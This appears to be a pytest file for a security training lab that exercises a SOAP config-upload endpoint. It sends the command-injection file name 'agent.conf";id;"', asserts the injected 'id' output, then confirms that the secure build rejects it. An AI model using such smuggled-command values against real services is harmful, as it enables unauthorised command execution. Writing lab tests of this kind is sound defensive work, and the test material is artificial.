"""Lab 25 soap-config-upload-base64, end to end through the NexaOps port (the gateway).

Uploads a configuration file as base64Binary, sends the walkthrough's file name (which runs id inside the staging
checks and solves the lab), then replays it against the secure build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

import base64

from conftest import secure_then_restore

LAB = "soap-config-upload-base64"
NS = "urn:nexaops:agent:config:v1"
CONTENT = base64.b64encode(b"interval=60\nretries=3\n").decode()
PAYLOAD = 'agent.conf";id;"'


def test_lab25_soap_config_upload_base64(api, academy):
    academy.fresh(LAB)
    wsdl = api.get("/soap/AgentConfig?wsdl", auth=False)
    assert wsdl.status_code == 200 and 'name="content" type="xsd:base64Binary"' in wsdl.text

    def upload(name, content=CONTENT):
        body = f"<t:UploadConfig><fileName>{name}</fileName><content>{content}</content></t:UploadConfig>"
        return api.soap("AgentConfig", NS, body, f"{NS}/UploadConfig")

    ok = upload("fra1-agent.conf")
    assert ok.status_code == 200 and "<settings>2</settings>" in ok.text, ok.text
    assert "<item>interval=60</item>" in ok.text
    bad = upload("fra1-agent.conf", "not base64!")
    assert bad.status_code == 500 and "content must be base64" in bad.text
    listed = api.soap("AgentConfig", NS, "<t:ListConfigs/>", f"{NS}/ListConfigs")
    assert "<fileName>fra1-agent.conf</fileName>" in listed.text

    exploit = upload(PAYLOAD)
    assert exploit.status_code == 200 and "uid=10001(svc-agent)" in exploit.text, exploit.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = upload(PAYLOAD)
        assert blocked.status_code == 500 and "fileName may only contain" in blocked.text

    def still_works():
        assert "<settings>2</settings>" in upload("dfw1-agent.conf").text

    secure_then_restore(academy, LAB, replay, still_works=still_works)
